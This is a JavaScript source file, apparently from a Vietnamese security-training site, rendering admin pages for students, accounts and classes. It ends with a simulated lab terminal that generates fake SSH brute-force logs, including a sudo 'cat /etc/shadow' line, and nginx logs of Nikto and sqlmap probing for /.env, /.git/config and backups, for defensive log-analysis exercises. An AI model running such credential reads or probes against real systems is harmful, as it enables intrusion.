  return `<div class="tbl-wrap"><table class="hv-tbl"><thead><tr>${th('name', 'Học viên')}${showCls ? '<th>Lớp</th>' : ''}${asg ? th('asg', 'Bài tập', 1) + th('avg', 'Điểm TB', 1) : ''}${th('docs', 'Tài liệu xem hết')}${lab ? th('lab', 'Lab', 1) : ''}${ctf ? th('ctfp', 'CTF', 1) : ''}${vid ? th('vid', 'Video', 1) : ''}${th('seen', 'Hoạt động')}</tr></thead><tbody>
    ${rows.map(r => { const e = E(r); return `<tr class="click" data-act="hvopen" data-id="${r.id}" tabindex="0">${hvName(r)}
      ${showCls ? `<td>${hvCls(r)}</td>` : ''}
      ${asg ? `<td class="r num">${e.asgN ? `${e.asg}/${e.asgN}${e.late ? ` <span class="pill warn">${e.late} trễ</span>` : ''}` : '<span class="muted">—</span>'}</td>
      <td class="r num">${e.avg == null ? '<span class="muted">—</span>' : `<span style="color:var(--${tone(e.avg)})">${e.avg}%</span>`}</td>` : ''}
      <td><span class="cell-bar">${bar(e.docsN ? e.docs / e.docsN * 100 : 0, 'ok')}<span class="num small">${e.docs || 0}/${e.docsN || 0}</span></span></td>
      ${lab ? `<td class="r num nowrap">${r.lab}/${S.totals.lab}</td>` : ''}
      ${ctf ? `<td class="r num nowrap">${e.ctf || 0}/${e.ctfN || 0} <span class="xs muted">· ${e.ctfPts || 0} đ</span></td>` : ''}
      ${vid ? `<td class="r num">${e.vids || 0}/${e.vidsN || 0}</td>` : ''}
      ${hvSeen(r)}</tr>`; }).join('') || `<tr><td colspan="${cols}"><div class="empty">${S.students.length ? 'Không có học viên khớp bộ lọc.' : 'Chưa có học viên. Tạo tài khoản ở mục Tài khoản.'}</div></td></tr>`}
    </tbody></table></div>`;
}
function vStudents() {
  if (arg) return vStudent(arg);
  need('classes', loadClasses);
  if (!need('sum', loadSum)) return skeleton('Học viên');
  const S = D.sum; if (!S) return skeleton('Học viên');
  const crs = curCourse(), def = !S.kind || S.kind === 'defense';
  if (!def && !['all', 'off', 'new', 'act', 'done'].includes(HV.st)) HV.st = 'all';
  const q = foFold(HV.q.trim()), wk = Date.now() - 7 * 864e5;
  const stOk = r => HV.st === 'all' || (HV.st === 'off' ? r.disabled : HV.st === 'new' ? !r.disabled && r.mustChange : HV.st === 'done' ? !r.disabled && !r.mustChange : HV.st === 'act' ? !r.disabled && r.lastSeen > wk : !r.disabled && r.status === HV.st);
  let rows = S.students.filter(r => (!q || foFold(r.name).includes(q) || r.username.includes(q)) && stOk(r));
  const E = r => r.ext || {}, val = { asg: r => E(r).asg || 0, avg: r => E(r).avg == null ? -1 : E(r).avg, docs: r => E(r).docs || 0, lab: r => r.lab, ctfp: r => E(r).ctfPts || 0, vid: r => E(r).vids || 0, name: r => r.name.split(' ').pop().toLowerCase() + ' ' + r.name.toLowerCase(), ready: r => r.ready == null ? -1 : r.ready, best: r => r.bestPct == null ? -1 : r.bestPct, prac: r => r.lab + r.scn + r.ctf, xp: r => r.xp.total, seen: r => r.lastSeen || 0 }[HV.sort] || (r => r.name);
  rows.sort((a, b) => { const x = val(a), y = val(b); return (typeof x === 'string' ? x.localeCompare(y, 'vi') : x - y) * HV.dir; });
  const th = (k, t, r) => `<th class="${r ? 'r' : ''}"><button data-act="hvsort" data-k="${k}" ${HV.sort === k ? `aria-sort="${HV.dir > 0 ? 'ascending' : 'descending'}"` : ''}>${t}${HV.sort === k ? (HV.dir > 0 ? ' ↑' : ' ↓') : ''}</button></th>`;
  const showCls = !CLS && (D.classes || []).filter(c => crs && c.courseId === crs.id).length > 1;
  if (!def && !['name', 'asg', 'avg', 'docs', 'lab', 'ctfp', 'vid', 'seen'].includes(HV.sort)) HV.sort = 'name';
  const live = S.students.filter(r => !r.disabled), nNew = live.filter(r => r.mustChange).length, nAct = live.filter(r => r.lastSeen > wk).length;
  const counts = Object.fromEntries(Object.keys(STATUS).map(k => [k, live.filter(r => r.status === k).length]));
  const opts = [['all', 'Tất cả trạng thái', S.students.length], ['act', 'Hoạt động 7 ngày qua', nAct], ['new', 'Chưa kích hoạt', nNew], ['done', 'Đã kích hoạt', live.length - nNew]]
    .concat(def ? Object.keys(STATUS).map(k => [k, STATUS[k][0], counts[k]]) : []).concat([['off', 'Đã khóa', S.students.length - live.length]]).filter(f => f[0] === 'all' || f[0] === HV.st || f[2]);
  const kpi = (k, v, d, act) => `<button class="tile hv-kpi ${HV.st === act && act !== 'all' ? 'on' : ''}" data-act="hvst" data-v="${HV.st === act ? 'all' : act}"><span class="k">${k}</span><span class="v">${v}</span><span class="d">${d}</span></button>`;
  const defTable = () => `<div class="tbl-wrap"><table class="hv-tbl"><thead><tr>${th('name', 'Học viên')}${showCls ? '<th>Lớp</th>' : ''}<th>Trạng thái</th>${th('ready', 'Sẵn sàng')}${th('best', 'Thi tốt nhất', 1)}${th('prac', 'Lab · TH · CTF', 1)}${th('xp', 'XP', 1)}${th('seen', 'Hoạt động')}</tr></thead><tbody>
    ${rows.map(r => `<tr class="click" data-act="hvopen" data-id="${r.id}" tabindex="0">${hvName(r)}
      ${showCls ? `<td>${hvCls(r)}</td>` : ''}<td>${r.disabled ? '<span class="muted">—</span>' : statusPill(r.status)}${r.weak.length ? `<div class="xs muted" style="margin-top:3px">Yếu: ${r.weak.slice(0, 3).map(m => 'M' + m).join(', ')}${r.weak.length > 3 ? '…' : ''}</div>` : ''}</td>
      <td>${r.ready != null ? `<span class="cell-bar">${bar(r.ready)}<span class="num small">${r.ready}%</span></span>` : '<span class="muted">—</span>'}</td>
      <td class="r num">${r.bestPct != null ? `<strong>${r.bestPct}%</strong><div class="xs muted">${r.attempts} bài</div>` : '<span class="muted">—</span>'}</td>
      <td class="r num nowrap small">${r.lab}/${S.totals.lab} · ${r.scn}/${S.totals.scn} · ${r.ctf}/${S.totals.ctf}</td><td class="r num"><strong>${r.xp.total}</strong></td>
      ${hvSeen(r)}</tr>`).join('') || `<tr><td colspan="${showCls ? 8 : 7}"><div class="empty">${S.students.length ? 'Không có học viên khớp bộ lọc.' : 'Chưa có học viên. Tạo tài khoản ở mục Tài khoản.'}</div></td></tr>`}
    </tbody></table></div>`;
  return `<div class="page"><div class="page-head"><div><h1>Học viên</h1><p class="sub">Khóa <strong>${esc(crs ? crs.name : '')}</strong>. Bấm vào một học viên để xem chi tiết; bấm vào ô số liệu để lọc nhanh.</p></div>
    <div class="row"><a class="btn ghost" href="${csvHref()}" download>${ic('down')}Xuất CSV</a><a class="btn" href="#/tai-khoan">${ic('plus')}Thêm học viên</a></div></div>
   <div class="grid g4">${kpi('Học viên', live.length, S.students.length - live.length ? `${S.students.length - live.length} tài khoản đã khóa` : 'Đang học', 'all')}
    ${kpi('Hoạt động 7 ngày', nAct, `${pct(nAct, live.length)}% số học viên`, 'act')}
    ${kpi('Chưa kích hoạt', nNew, 'Chưa đăng nhập lần nào', 'new')}
    ${def ? kpi('Sẵn sàng thi', counts.ready, `${counts.near} gần đạt · ${counts.none} chưa thi thử`, 'ready') : kpi('Đã kích hoạt', live.length - nNew, `${pct(live.length - nNew, live.length)}% số học viên`, 'done')}</div>
   <section class="card flush"><div class="hv-bar">
     <label class="hv-search"><span class="sr">Tìm học viên</span>${ic('search')}<input type="search" id="hv-q" data-chg="hvq" value="${esc(HV.q)}" placeholder="Tìm theo tên hoặc tên đăng nhập"></label>
     ${classPicker(crs && crs.id)}
     <label class="row hv-sel">Trạng thái<select data-chg="hvstsel">${opts.map(f => `<option value="${f[0]}" ${HV.st === f[0] ? 'selected' : ''}>${f[1]} (${f[2]})</option>`).join('')}</select></label>
     <span class="xs muted hv-count">${rows.length} / ${S.students.length} học viên</span></div>
    ${def ? defTable() : extTable(rows, showCls, th, S)}</section></div>`;
}
function vStudent(id) {
  D.stu = D.stu || {}; need('classes', loadClasses);
  if (D.stu[id] === undefined) { if (!loading['stu' + id]) loading['stu' + id] = api('admin/student?id=' + encodeURIComponent(id)).then(v => { D.stu[id] = v; }).catch(e => { D.stu[id] = null; toast(e.message); }).finally(() => { delete loading['stu' + id]; render(); }); return skeleton('Học viên'); }
  const d = D.stu[id]; if (!d) return `<div class="page"><div class="card empty">Không tìm thấy học viên. <a href="#/hoc-vien">Về danh sách</a></div></div>`;
  const r = d.student, tr = tierOf(r.xp.total);
  const chk = (list, label, extra) => `<div class="stack tight"><div class="row between"><h3>${label}</h3><span class="pill num">${list.filter(x => x.at).length}/${list.length}</span></div>${list.map(x => `<div class="task ${x.at ? 'done' : ''}"><span class="box">${x.at ? '✓' : ''}</span><div class="grow"><span>${esc(x.t)}</span>${extra ? extra(x) : ''}</div><span class="xs muted">${x.at ? dt(x.at) : ''}</span></div>`).join('')}</div>`;
  return `<div class="page">
   <div class="page-head"><div><div class="crumb"><a href="#/hoc-vien">Học viên</a> / ${esc(r.username)}</div>
     <div class="row" style="gap:14px"><span class="avatar" style="width:48px;height:48px;font-size:1rem">${esc(initials(r.name))}</span><div><h1>${esc(r.name)}${r.staff ? ' <span class="pill info" style="vertical-align:middle">Trợ giảng · ẩn khỏi xếp hạng</span>' : ''}</h1><p class="small muted">${esc(r.username)} · ${r.lastLogin ? 'đăng nhập ' + ago(r.lastLogin).toLowerCase() : 'chưa đăng nhập lần nào'}${r.mustChange ? ' · chưa đổi mật khẩu tạm' : ''}</p></div>${r.disabled ? '<span class="pill">Đã khóa</span>' : statusPill(r.status)}</div></div>
    <div class="row"><button class="btn ghost sm" data-act="ustaff" data-id="${r.id}" data-on="${r.staff ? 0 : 1}" title="Trợ giảng vẫn học bình thường nhưng không hiện điểm trên bảng Xếp hạng và Prompt Challenge">${r.staff ? 'Hiện lại trên xếp hạng' : 'Đánh dấu trợ giảng (ẩn xếp hạng)'}</button>${(D.classes || []).filter(c => !r.classIds.includes(c.id)).length ? `<label class="row" style="gap:6px;font-size:.86rem;font-weight:600;color:var(--ink-2)">Thêm vào lớp<select data-chg="uaddcls" data-id="${r.id}" style="width:auto"><option value="">Chọn lớp…</option>${D.classes.filter(c => !r.classIds.includes(c.id)).map(c => `<option value="${c.id}">${esc(c.name)} · ${esc(c.courseName)}</option>`).join('')}</select></label>` : ''}<button class="btn ghost" data-act="urename" data-id="${r.id}">Đổi tên</button><button class="btn ghost" data-act="ureset" data-id="${r.id}">${ic('key')}Đặt lại mật khẩu</button><button class="btn ghost" data-act="${r.disabled ? 'uenable' : 'udisable'}" data-id="${r.id}">${ic('lock')}${r.disabled ? 'Mở khóa' : 'Khóa'}</button></div></div>
   <div class="row" style="gap:6px"><span class="small muted">Lớp và khóa học:</span>${r.classIds.map(id => { const c = (D.classes || []).find(x => x.id === id); return c ? `<span class="pill">${esc(c.name)} · ${esc(c.courseName)}<button class="pill-x" data-act="urmcls" data-id="${r.id}" data-c="${c.id}" aria-label="Rút khỏi lớp ${esc(c.name)}" title="Rút khỏi lớp">${ic('x')}</button></span>` : ''; }).join('') || '<span class="pill warn">Chưa thuộc lớp nào</span>'}</div>
   <div class="tiles">
    <div class="tile"><span class="k">Mức sẵn sàng</span><span class="v" style="color:var(--${r.ready == null ? 'ink' : tone(r.ready)})">${r.ready != null ? r.ready + '%' : '—'}</span><span class="d">TB 3 bài thi gần nhất</span></div>
    <div class="tile"><span class="k">Bài thi tốt nhất</span><span class="v">${r.bestPct != null ? r.bestPct + '%' : '—'}</span><span class="d">${r.lastPct != null ? 'Gần nhất ' + r.lastPct + '%' : 'Chưa thi'}</span></div>
    <div class="tile"><span class="k">Bài đã làm</span><span class="v">${r.attempts}</span><span class="d">${r.exams} bài thi, ${r.attempts - r.exams} luyện tập</span></div>
    <div class="tile"><span class="k">Ước tính theo blueprint</span><span class="v" style="color:var(--${r.bp == null ? 'ink' : tone(r.bp)})">${r.bp != null ? r.bp + '%' : '—'}</span><span class="d num">${r.answered ? `Đúng ${r.accuracy}% của ${r.answered} câu${r.bpCover < 100 ? `, phủ ${r.bpCover}% đề` : ''}` : 'Chưa trả lời câu nào'}</span></div>
    <div class="tile"><span class="k">Flashcard đã nhớ</span><span class="v">${(r.flash || {}).kKnown || 0}<small>/${FLASH.length}</small></span><span class="d">${(r.flash || {}).kReview || 0} thẻ cần xem lại · ${(r.flash || {}).qKnown || 0} thẻ quiz</span></div>
    <div class="tile"><span class="k">XP</span><span class="v">${r.xp.total}</span><span class="d row" style="gap:6px">${badge(tr.i, 16)}${esc(tr.name)}</span></div>
   </div>
   <div class="split">
    ${accCard('Độ chính xác', '', d.modules, { empty: 'Học viên chưa làm bài nào.' })}
    <section class="card stack loose">${chk(d.learned, 'Lộ trình: module đã học')}${chk(d.lab, 'Lab terminal')}${chk(d.scn, 'Tình huống')}${chk(d.ctf, 'CTF', x => x.wrong ? `<span class="xs muted"> · ${x.wrong} lần nộp sai</span>` : '')}</section>
   </div>
   <section class="card flush"><div class="card-h"><h2>Lịch sử bài làm</h2><span class="small muted">Bấm để xem lại từng câu</span></div>
    <div class="tbl-wrap" style="margin-top:14px"><table><thead><tr><th>Thời gian</th><th>Chế độ</th><th>Phạm vi</th><th class="r">Số câu</th><th class="r">Đúng</th><th>Kết quả</th><th class="r">Điểm</th><th class="r">Thời lượng</th></tr></thead><tbody>
    ${d.attempts.map(a => `<tr class="click" data-act="attopen" data-id="${a.id}" tabindex="0"><td class="small">${dt(a.endedAt)}</td><td>${a.mode === 'exam' ? '<span class="pill acc">Thi</span>' : '<span class="pill">Luyện</span>'}</td><td class="small">${a.mod ? 'M' + a.mod + '. ' + esc(MODS[a.mod - 1]) : 'Cả 20 module'}</td><td class="r num">${a.n}</td><td class="r num">${a.correct}</td><td><span class="cell-bar">${bar(a.pct)}<span class="num small">${a.pct}%</span></span></td><td class="r num">${a.mode === 'exam' ? a.score : '—'}</td><td class="r num small">${a.endedAt - a.startedAt < 60000 ? '< 1' : Math.round((a.endedAt - a.startedAt) / 60000)} phút</td></tr>`).join('') || '<tr><td colspan="8"><div class="empty">Chưa có bài làm.</div></td></tr>'}
    </tbody></table></div></section>
   <section class="card"><div class="card-h"><h2>Hoạt động</h2></div>${feed(d.events, false)}</section>
  </div>`;
}

/* ---------- quản trị: tài khoản ---------- */
// Trang Tài khoản: chỉ số (bấm để lọc), form tạo tài khoản mở khi cần, bảng tài khoản có tìm kiếm và lọc theo lớp, trạng thái.
const AC = { q: '', st: 'all', open: false };
function vAccounts() {
  if (!need('classes', loadClasses)) return skeleton('Tài khoản');
  if (!need('sum', loadSum)) return skeleton('Tài khoản');
  const S = D.sum; if (!S) return skeleton('Tài khoản');
  const crs = curCourse(), mine = (D.classes || []).filter(c => crs && c.courseId === crs.id);
  const st = r => r.disabled ? 'off' : r.mustChange ? 'new' : 'on', q = foFold(AC.q.trim());
  const n = { all: S.students.length, on: 0, new: 0, off: 0 }; for (const r of S.students) n[st(r)]++;
  const rows = S.students.filter(r => (AC.st === 'all' || st(r) === AC.st) && (!q || foFold(r.name).includes(q) || r.username.includes(q)))
    .sort((a, b) => (a.name.split(' ').pop() + ' ' + a.name).localeCompare(b.name.split(' ').pop() + ' ' + b.name, 'vi'));
  const showCls = !CLS && mine.length > 1;
  const kpi = (k, v, d, f, tone) => `<button class="tile hv-kpi ${AC.st === f && f !== 'all' ? 'on' : ''}" data-act="acst" data-v="${AC.st === f ? 'all' : f}"><span class="k">${k}</span><span class="v" ${tone ? `style="color:var(--${tone})"` : ''}>${v}</span><span class="d">${d}</span></button>`;
  const pill = r => ({ off: '<span class="pill">Đã khóa</span>', new: '<span class="pill warn">Chưa đổi mật khẩu</span>', on: '<span class="pill ok">Đang dùng</span>' })[st(r)];
  const form = AC.open ? `<form class="card stack" data-form="mkusers"><div class="card-h"><h2>Tạo tài khoản</h2><button type="button" class="icon-btn" data-act="acnewx" aria-label="Đóng">${ic('x')}</button></div>
     <div class="ac-form"><label class="field" for="mk-l">Mỗi dòng một học viên: tên đăng nhập, họ tên<span class="hint">Tên đăng nhập gồm a-z, 0-9, dấu chấm, gạch dưới, gạch ngang. Có thể dán thẳng 2 cột từ Excel. Tên đăng nhập đã có sẽ được thêm vào lớp, không tạo trùng.</span>
       <textarea id="mk-l" rows="7" placeholder="an.nguyen, Nguyễn Văn An&#10;binh.tran, Trần Thị Bình" spellcheck="false"></textarea></label>
      <div class="stack"><label class="field" for="mk-c">Xếp vào lớp${mine.length ? `<select id="mk-c">${mine.map(c => `<option value="${c.id}" ${(clsInCourse() ? c.id === clsInCourse() : c.open) ? 'selected' : ''}>${esc(c.name)}</option>`).join('')}</select>` : `<span class="hint">Khóa này chưa có lớp. <a href="#/lop-hoc">Tạo lớp trước</a>.</span>`}</label>
       <p class="xs muted">Mỗi tài khoản nhận một mật khẩu tạm, hiện một lần sau khi tạo. Học viên phải đổi mật khẩu ở lần đăng nhập đầu.</p>
       <div class="row"><button class="btn" ${mine.length ? '' : 'disabled'}>${ic('plus')}Tạo tài khoản</button><button type="button" class="btn ghost" data-act="acnewx">Hủy</button></div></div></div></form>` : '';
  return `<div class="page"><div class="page-head"><div><h1>Tài khoản</h1><p class="sub">Tài khoản học viên của khóa <strong>${esc(crs ? crs.name : '')}</strong>. Học viên cũng có thể tự đăng ký bằng mã lớp (mục Lớp học).</p></div>
     ${AC.open ? '' : `<button class="btn" data-act="acnew">${ic('plus')}Tạo tài khoản</button>`}</div>
   <div class="grid g4">${kpi('Tài khoản', n.all, 'Tất cả học viên của khóa', 'all')}${kpi('Đang dùng', n.on, `${pct(n.on, n.all)}% đã đổi mật khẩu`, 'on', 'ok')}${kpi('Chưa đổi mật khẩu', n.new, 'Chưa đăng nhập lần nào', 'new', n.new ? 'warn' : '')}${kpi('Đã khóa', n.off, 'Không đăng nhập được', 'off')}</div>
   ${form}
   <section class="card flush"><div class="hv-bar">
     <label class="hv-search"><span class="sr">Tìm tài khoản</span>${ic('search')}<input type="search" id="ac-q" value="${esc(AC.q)}" placeholder="Tìm theo tên hoặc tên đăng nhập"></label>
     ${classPicker(crs && crs.id)}
     <label class="row hv-sel">Trạng thái<select data-chg="acstsel">${[['all', 'Tất cả'], ['on', 'Đang dùng'], ['new', 'Chưa đổi mật khẩu'], ['off', 'Đã khóa']].map(f => `<option value="${f[0]}" ${AC.st === f[0] ? 'selected' : ''}>${f[1]} (${n[f[0]]})</option>`).join('')}</select></label>
     <span class="xs muted hv-count">${rows.length} / ${n.all} tài khoản</span></div>
    <div class="tbl-wrap"><table class="hv-tbl"><thead><tr><th>Học viên</th>${showCls ? '<th>Lớp</th>' : ''}<th>Trạng thái</th><th>Đăng nhập gần nhất</th><th class="r">Thao tác</th></tr></thead><tbody>
     ${rows.map(r => `<tr><td><a class="name-cell" href="#/hoc-vien/${r.id}"><span class="avatar">${esc(initials(r.name))}</span><span><strong>${esc(r.name)}</strong><span class="mono">${esc(r.username)}${r.staff ? ' <span class="pill info">Trợ giảng</span>' : ''}</span></span></a></td>
       ${showCls ? `<td>${hvCls(r)}</td>` : ''}<td>${pill(r)}</td><td class="small nowrap ${r.lastLogin ? '' : 'muted'}">${ago(r.lastLogin)}</td>
       <td class="r"><span class="row ac-acts"><button class="btn ghost sm" data-act="ureset" data-id="${r.id}" title="Đặt lại mật khẩu">${ic('key')}Mật khẩu</button><button class="btn ghost sm" data-act="${r.disabled ? 'uenable' : 'udisable'}" data-id="${r.id}">${ic('lock')}${r.disabled ? 'Mở khóa' : 'Khóa'}</button><button class="btn danger sm ${delArmed === r.id ? 'armed' : ''}" data-act="udelete" data-id="${r.id}" ${delArmed === r.id ? '' : 'aria-label="Xóa tài khoản"'}>${delArmed === r.id ? 'Bấm lần nữa để xóa' : ic('x')}</button></span></td></tr>`).join('') || `<tr><td colspan="${showCls ? 5 : 4}"><div class="empty">${n.all ? 'Không có tài khoản khớp bộ lọc.' : 'Chưa có tài khoản học viên. Bấm Tạo tài khoản.'}</div></td></tr>`}
     </tbody></table></div><p class="xs muted ac-note">Xóa tài khoản sẽ xóa luôn toàn bộ bài làm của học viên. Muốn giữ kết quả thì chọn Khóa.</p></section>
  </div>`;
}
let delArmed = '';
const showCode = {};
let CLS_NEW = false;
// Trang Lớp học (giảng viên): chỉ hiện các lớp của khóa đang chọn ở ô "Khóa học"; đổi khóa để xem lớp khóa khác.
function vClasses() {
  if (!need('classes', loadClasses)) return skeleton('Lớp học');
  const crs = curCourse(), cs = (D.classes || []).filter(c => crs && c.courseId === crs.id);
  const total = cs.reduce((a, c) => a + c.students, 0), open = cs.filter(c => c.open).length;
  const form = CLS_NEW ? `<form class="card stack" data-form="clsnew"><div class="card-h"><h2>Tạo lớp mới trong khóa ${esc(crs ? crs.name : '')}</h2><button type="button" class="icon-btn" data-act="clsnewx" aria-label="Đóng">${ic('x')}</button></div>
     <input type="hidden" id="cn-k" value="${esc(crs ? crs.id : '')}">${clsFields('cn', {}, true)}
     <div class="row"><button class="btn">${ic('plus')}Tạo lớp</button><button type="button" class="btn ghost" data-act="clsnewx">Hủy</button></div></form>` : '';
  return `<div class="page"><div class="page-head"><div><h1>Lớp học</h1><p class="sub">Các lớp của khóa <strong>${esc(crs ? crs.name : '')}</strong>. Muốn xem lớp của khóa khác, đổi khóa ở ô <strong>Khóa học</strong> bên trái.</p></div>
     ${CLS_NEW ? '' : `<button class="btn" data-act="clsnew">${ic('plus')}Tạo lớp mới</button>`}</div>
   <div class="grid g3 cls-kpi"><div class="tile"><span class="k">Số lớp</span><span class="v">${cs.length}</span></div><div class="tile"><span class="k">Học viên</span><span class="v">${total}</span></div><div class="tile"><span class="k">Đang mở đăng ký</span><span class="v">${open}<small>/${cs.length}</small></span></div></div>
   ${form}
   <section class="card flush"><div class="tbl-wrap"><table class="cls-tbl"><thead><tr><th>Tên lớp</th><th>Mã đăng ký</th><th>Đăng ký</th><th class="r">Học viên</th><th class="r">Thao tác</th></tr></thead><tbody>
    ${cs.map(c => `<tr><td><strong>${esc(c.name)}</strong><br><span class="xs muted">Tạo ${new Date(c.createdAt).toLocaleDateString('vi-VN')}</span></td>
      <td><span class="row" style="gap:6px;flex-wrap:nowrap"><code style="font-size:.9rem">${showCode[c.id] ? esc(c.code) : '••••••••••'}</code><button class="btn ghost sm" data-act="codeshow" data-id="${c.id}">${showCode[c.id] ? 'Ẩn' : 'Hiện'}</button><button class="btn ghost sm" data-act="codecopy" data-id="${c.id}" aria-label="Sao chép mã">${ic('copy')}</button></span></td>
      <td><span class="row" style="gap:4px;flex-wrap:wrap">${c.open ? '<span class="pill ok">Đang mở</span>' : '<span class="pill">Đã đóng</span>'}${c.free ? '<span class="pill acc" title="Học viên tự vào, không cần mã">Miễn phí</span>' : ''}</span></td>
      <td class="r num"><a href="#/hoc-vien" data-act="clsview" data-id="${c.id}">${c.students}</a></td>
      <td class="r"><span class="row" style="justify-content:flex-end;gap:6px;flex-wrap:nowrap"><button class="btn ghost sm" data-act="clsfree" data-id="${c.id}" data-v="${c.free ? 0 : 1}" title="${c.free ? 'Tắt tham gia miễn phí' : 'Cho tham gia miễn phí (không cần mã)'}">${c.free ? 'Tắt Free' : 'Bật Free'}</button><button class="btn ghost sm" data-act="${c.open ? 'clsclose' : 'clsopen'}" data-id="${c.id}">${c.open ? 'Đóng đăng ký' : 'Mở đăng ký'}</button><button class="btn ghost sm" data-act="clsedit" data-id="${c.id}">Sửa</button>${c.students ? '' : `<button class="btn danger sm ${delArmed === c.id ? 'armed' : ''}" data-act="clsdel" data-id="${c.id}">${delArmed === c.id ? 'Bấm lần nữa để xóa' : 'Xóa'}</button>`}</span></td></tr>`).join('') || '<tr><td colspan="5"><div class="empty">Khóa này chưa có lớp nào. Bấm <strong>Tạo lớp mới</strong> để tạo.</div></td></tr>'}
    </tbody></table></div></section>
   <p class="small muted">Học viên tự đăng ký tại <strong>${esc(location.origin)}/#/dang-ky</strong> bằng mã của lớp đang mở. Đóng đăng ký khi lớp đủ người; đổi mã bằng nút Sửa, mã cũ hết hiệu lực ngay.</p></div>`;
}
function clsFields(p, c, fixed) {
  const crs = (ME.courses || []);
  return `${fixed ? '' : `<label class="field" for="${p}-k">Khóa học<select id="${p}-k">${crs.map(k => `<option value="${k.id}" ${(c.courseId ? c.courseId === k.id : k.id === COURSE) ? 'selected' : ''}>${esc(k.name)}</option>`).join('')}</select></label>`}<div class="grid g2" style="gap:12px"><label class="field" for="${p}-n">Tên lớp<input type="text" id="${p}-n" value="${esc(c.name || '')}" maxlength="60" placeholder="Ví dụ: Proactive Defense K12 tối 2-4-6" required></label>
   <label class="field" for="${p}-c">Mã đăng ký<span class="hint">6-64 ký tự, không có khoảng trắng</span><span class="row" style="flex-wrap:nowrap;gap:6px"><input type="text" id="${p}-c" value="${esc(c.code || '')}" maxlength="64" autocomplete="off" spellcheck="false" style="font-family:var(--mono)" required><button type="button" class="btn ghost sm" data-act="codegen" data-p="${p}">Tạo ngẫu nhiên</button></span></label></div>
   <label class="check"><input type="checkbox" id="${p}-f" ${c.free ? 'checked' : ''}><span>Cho tham gia miễn phí <span class="hint" style="font-weight:400">— học viên tự vào khóa mà không cần mã (mã vẫn dùng được). Lớp phải đang mở đăng ký.</span></span></label>`;
}
async function refreshMe() { try { const d = await api('me'); ME = d.user; } catch (e) {} }
async function crsAction(body) { try { const r = await api('admin/course', body); delete D.acourses; await refreshMe(); return r; } catch (e) { toast(e.message); return null; } }
async function vidAction(body) { try { const r = await api('admin/video', body); delete D.acourses; Object.keys(D).filter(k => k.startsWith('course:')).forEach(k => delete D[k]); CMT.vid = ''; return r; } catch (e) { toast(e.message); return null; } }
async function clsAction(body) { try { const r = await api('admin/class', body); delete D.classes; delete D.sum; delete D.acourses; return r; } catch (e) { toast(e.message); return null; } }
function credModal(list, errors, title) {
  const text = list.map(c => `${c.name}\tTên đăng nhập: ${c.username}\tMật khẩu tạm: ${c.password}`).join('\n');
  MODAL = { wide: true, text, html: `<div class="row between"><h2>${esc(title)}</h2><button class="icon-btn" data-act="modalclose" aria-label="Đóng">${ic('x')}</button></div>
    ${list.length ? `<p class="note warn small">Mật khẩu tạm chỉ hiện một lần. Sao chép hoặc ghi lại trước khi đóng. Địa chỉ đăng nhập: <strong>${esc(location.origin)}</strong></p>
    <div class="tbl-wrap"><table><thead><tr><th>Họ tên</th><th>Tên đăng nhập</th><th>Mật khẩu tạm</th></tr></thead><tbody>${list.map(c => `<tr><td>${esc(c.name)}${c.className ? `<br><span class="xs muted">${esc(c.className)}</span>` : ''}</td><td class="mono">${esc(c.username)}</td><td class="mono"><strong>${esc(c.password)}</strong></td></tr>`).join('')}</tbody></table></div>
    <div class="row"><button class="btn" data-act="copycred">${ic('copy')}Sao chép tất cả</button><button class="btn ghost" data-act="modalclose">Đã ghi lại, đóng</button></div>` : ''}
    ${errors && errors.length ? `<div class="err"><strong>Không tạo được ${errors.length} dòng:</strong><br>${errors.map(esc).join('<br>')}</div>` : ''}` };
  render();
}
async function userAction(id, action, extra) {
  try { const r = await api('admin/user', Object.assign({ id, action }, extra || {})); delete D.sum; if (D.stu) delete D.stu[id]; return r; } catch (e) { toast(e.message); return null; }
}

/* ---------- lab terminal (mô phỏng) ---------- */
const HOME = '/home/analyst';
const labDone = () => new Set(D.labp ? D.labp.lab : []); // tiến độ chung cho hai khóa
function mkAuth() {
  const out = []; let t = 2 * 3600 + 14 * 60 + 7;
  const ts = () => { const h = String(Math.floor(t / 3600)).padStart(2, '0'), m = String(Math.floor(t % 3600 / 60)).padStart(2, '0'), s = String(t % 60).padStart(2, '0'); return `Nov 12 ${h}:${m}:${s}`; };
  const users = ['root', 'admin', 'deploy', 'test', 'oracle', 'root', 'deploy'];
  out.push('Nov 12 01:58:21 jump01 sshd[2101]: Accepted publickey for analyst from 10.0.99.12 port 50122 ssh2');
  for (let i = 0; i < 42; i++) { out.push(`${ts()} jump01 sshd[${2200 + i}]: Failed password for ${users[i % users.length]} from 203.0.113.77 port ${51000 + i * 7} ssh2`); t += 19 + (i % 5);
    if (i % 7 === 3) { out.push(`${ts()} jump01 sshd[${2300 + i}]: Failed password for admin from 198.51.100.23 port ${40100 + i} ssh2`); t += 11; } }
  out.push(`${ts()} jump01 sshd[2290]: Accepted password for deploy from 203.0.113.77 port 51412 ssh2`); t += 4;
  out.push(`${ts()} jump01 sshd[2290]: pam_unix(sshd:session): session opened for user deploy by (uid=0)`); t += 65;
  out.push(`${ts()} jump01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow`);
  out.push('Nov 12 08:02:10 jump01 sshd[3120]: Accepted publickey for analyst from 10.0.99.12 port 50844 ssh2');
  return out.join('\n') + '\n';
}
function mkNginx() {
  const ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)', nk = 'Nikto/2.5.0', sq = 'sqlmap/1.8.2#stable (https://sqlmap.org)';
  const L = [['10.0.10.14', 'GET /index.html', 200, 5120, ua], ['10.0.10.31', 'GET /products?id=3', 200, 3311, ua], ['10.0.10.14', 'GET /favicon.ico', 404, 162, ua],
    ['192.0.2.66', 'GET /robots.txt', 200, 68, nk], ['192.0.2.66', 'GET /wp-login.php', 404, 162, nk], ['192.0.2.66', 'GET /.env', 404, 162, nk], ['10.0.99.12', 'GET /admin/health', 200, 21, 'curl/8.5.0'],
    ['192.0.2.66', 'GET /phpmyadmin/', 404, 162, nk], ['192.0.2.66', 'GET /admin', 404, 162, nk], ['192.0.2.66', 'GET /.git/config', 404, 162, nk], ['192.0.2.66', 'GET /backup.zip', 404, 162, nk],
    ['10.0.10.31', 'POST /cart/add', 302, 0, ua], ['192.0.2.66', 'GET /config.php.bak', 404, 162, nk], ['192.0.2.66', 'GET /server-status', 403, 153, nk], ['192.0.2.66', 'GET /api/v1/users', 401, 41, nk],
